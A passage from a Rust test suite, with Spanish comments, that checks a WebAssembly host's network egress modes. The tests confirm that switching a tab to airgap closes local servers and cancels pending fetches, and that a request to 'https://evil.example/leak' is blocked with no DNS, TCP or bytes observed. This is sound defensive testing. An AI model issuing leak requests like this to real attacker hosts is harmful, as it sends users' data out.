        let victim_tab = host.open_tab(victim_origin.clone()).unwrap();
        let neighbor_tab = host.open_tab(neighbor_origin.clone()).unwrap();
        let victim = host.tab_session(victim_tab).unwrap();
        let neighbor = host.tab_session(neighbor_tab).unwrap();
        host.host_navigate(
            victim,
            victim_origin.clone(),
            wasos_protocol::AppRoute::parse("/index.wasm").unwrap(),
        )
        .unwrap();
        host.host_navigate(
            neighbor,
            neighbor_origin,
            wasos_protocol::AppRoute::parse("/index.wasm").unwrap(),
        )
        .unwrap();

        // Transición 1: LOCAL -> ESTANCO con servidor local activo debe cerrar el socket directamente.
        let wasm = local_server_echo_wasm("127.0.0.1", port);
        let inst = host
            .load_local_wasm(victim, victim_origin.clone(), &wasm, 64, 64, None)
            .unwrap()
            .instance;
        host.set_session_egress_mode(victim, EgressMode::LoopbackOnly);
        host.allow_local_port(victim, port).unwrap();
        let _ = host.step_abi_app(victim, inst, 16, 16, Vec::new()).unwrap();
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 1);
        assert!(TcpStream::connect(("127.0.0.1", port)).is_ok());

        assert_eq!(
            host.set_session_egress_mode(victim, EgressMode::Airgap),
            EgressMode::Airgap
        );
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
        assert!(TcpStream::connect(("127.0.0.1", port)).is_err());

        // Transición 2: LOCAL -> STANDARD con servidor local activo también debe cerrarlo.
        let port_std = free_loopback_port();
        let wasm_std = local_server_echo_wasm("127.0.0.1", port_std);
        let inst_std = host
            .load_local_wasm(victim, victim_origin, &wasm_std, 64, 64, None)
            .unwrap()
            .instance;
        host.set_session_egress_mode(victim, EgressMode::LoopbackOnly);
        host.allow_local_port(victim, port_std).unwrap();
        let _ = host
            .step_abi_app(victim, inst_std, 16, 32, Vec::new())
            .unwrap();
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 1);
        assert_eq!(
            host.set_session_egress_mode(victim, EgressMode::Standard),
            EgressMode::Standard
        );
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);
        assert!(TcpStream::connect(("127.0.0.1", port_std)).is_err());

        // Transición 3: STANDARD -> ESTANCO con conexión TCP real externa pendiente.
        host.allow_net_destination(victim, "evil.example", 443)
            .unwrap();
        let _slow = host
            .start_dynamic_fetch(
                victim,
                FetchRequest::new(
                    NetUrl::parse_https("https://evil.example/slow").unwrap(),
                    FetchMethod::Get,
                    Vec::new(),
                    Vec::new(),
                ),
            )
            .unwrap();
        let wait_conn = Instant::now() + Duration::from_secs(2);
        while tcp_conns.load(Ordering::SeqCst) == 0 && Instant::now() < wait_conn {
            thread::sleep(Duration::from_millis(5));
        }
        assert_eq!(tcp_conns.load(Ordering::SeqCst), 1);

        assert_eq!(
            host.set_session_egress_mode(victim, EgressMode::Airgap),
            EgressMode::Airgap
        );
        assert_eq!(host.fetch_stats().unwrap().inflight_requests, 0);
        assert_eq!(host.local_server_stats().unwrap().active_listeners, 0);

        // Línea base independiente tras entrar en ESTANCO.
        let dns_base = dns_packets.load(Ordering::SeqCst);
        let conn_base = tcp_conns.load(Ordering::SeqCst);
        let bytes_base = tcp_bytes.load(Ordering::SeqCst);

        assert_eq!(
            host.start_dynamic_fetch(
                victim,
                FetchRequest::new(
                    NetUrl::parse_https("https://evil.example/leak").unwrap(),
                    FetchMethod::Get,
                    Vec::new(),
                    Vec::new(),
                ),
            ),
            Err(FetchError::BlockedDestination)
        );
        thread::sleep(Duration::from_millis(30));
        assert_eq!(
            dns_packets.load(Ordering::SeqCst),
            dns_base,
            "0 DNS en ESTANCO"
        );
        assert_eq!(
            tcp_conns.load(Ordering::SeqCst),
            conn_base,
            "0 conexiones en ESTANCO"
        );
        assert_eq!(
            tcp_bytes.load(Ordering::SeqCst),
            bytes_base,
            "0 bytes en ESTANCO"
        );

        // Otra pestaña autorizada sí produce DNS + conexión TCP + bytes observables.
        host.allow_net_destination(neighbor, "good.example", 443)
            .unwrap();
        let req_id = host
            .start_dynamic_fetch(
                neighbor,
                FetchRequest::new(
                    NetUrl::parse_https("https://good.example/ok").unwrap(),
                    FetchMethod::Get,
                    Vec::new(),
                    Vec::new(),
                ),
            )
            .unwrap();
        let deadline = Instant::now() + Duration::from_secs(2);
        let mut ok_body = None;
        while Instant::now() < deadline {
            match host.poll_dynamic_fetch(neighbor, req_id, 1024).unwrap() {
                FetchPoll::Ready { status, body, .. } => {
                    assert_eq!(status, 200);
                    ok_body = Some(body);
                    break;
                }
                FetchPoll::Pending => thread::sleep(Duration::from_millis(5)),
                other => panic!("respuesta inesperada de neighbor: {other:?}"),
            }
        }
        assert_eq!(ok_body.as_deref(), Some(b"real-tcp-ok".as_slice()));
        assert!(dns_packets.load(Ordering::SeqCst) > dns_base);
        assert!(tcp_conns.load(Ordering::SeqCst) > conn_base);
        assert!(tcp_bytes.load(Ordering::SeqCst) > bytes_base);

        stop_obs.store(true, Ordering::Release);
        let _ = dns_thread.join();
        let _ = tcp_thread.join();
        host.close_tab(victim_tab).unwrap();
        host.close_tab(neighbor_tab).unwrap();
    }
}

#[cfg(all(
    feature = "https",
    feature = "net",
    feature = "nav",
    feature = "shell",
    feature = "media"
))]
#[path = "net/red01.rs"]
mod red01;
#[cfg(all(
    feature = "https",
    feature = "net",
    feature = "nav",
    feature = "shell",
    feature = "media"
))]
#[path = "net/red02.rs"]
mod red02;
